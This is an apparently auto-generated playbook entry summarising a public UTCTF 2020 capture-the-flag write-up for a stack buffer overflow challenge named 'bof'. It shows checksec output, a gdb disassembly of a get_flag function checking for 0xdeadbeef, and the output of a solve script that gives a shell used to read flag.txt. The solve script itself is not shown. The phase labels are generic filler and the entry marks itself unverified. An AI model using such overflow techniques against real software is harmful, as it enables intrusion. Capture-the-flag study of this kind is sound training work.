# bof

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DB57CEBD7E1D63D9`
> Repository: ByteBandits/writeups
> Original path: utctf-2020/pwn/bof/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/utctf-2020/pwn/bof/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** UTCTF 2020
**Difficulty:** 

## Description

Public utctf 2020 write-up for bof.

## Concept

Reproduce the documented solution for bof and recover the flag.

## Objective

Reproduce the documented solution for bof and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, gdb, checksec, strings

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : ENABLED
PIE       : disabled
RELRO     : Partial
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```asm
gdb-peda$ disass get_flag 
Dump of assembler code for function get_flag:
   0x00000000004005ea :     push   rbp
   0x00000000004005eb :     mov    rbp,rsp
   0x00000000004005ee :     sub    rsp,0x20
   0x00000000004005f2 :     mov    DWORD PTR [rbp-0x14],edi
   0x00000000004005f5 :    cmp    DWORD PTR [rbp-0x14],0xdeadbeef
   0x00000000004005fc :    jne    0x400628 
   0x00000000004005fe :    mov    QWORD PTR [rbp-0x10],0x400700
   0x0000000000400606 :    mov    QWORD PTR [rbp-0x8],0x0
   0x000000000040060e :    mov    rax,QWORD PTR [rbp-0x10]
   0x0000000000400612 :    lea    rcx,[rbp-0x10]
   0x0000000000400616 :    mov    edx,0x0
   0x000000000040061b :    mov    rsi,rcx
   0x000000000040061e :    mov    rdi,rax
   0x0000000000400621 :    call   0x400490 
   0x0000000000400626 :    jmp    0x400629 
   0x0000000000400628 :    nop
   0x0000000000400629 :    leave  
   0x000000000040062a :    ret
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
python solve.py
I really like strings! Please give me a good one!
Thanks for the string
ls
flag.txt
cat flag.txt
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `utctf-2020/pwn/bof/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/utctf-2020/pwn/bof/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
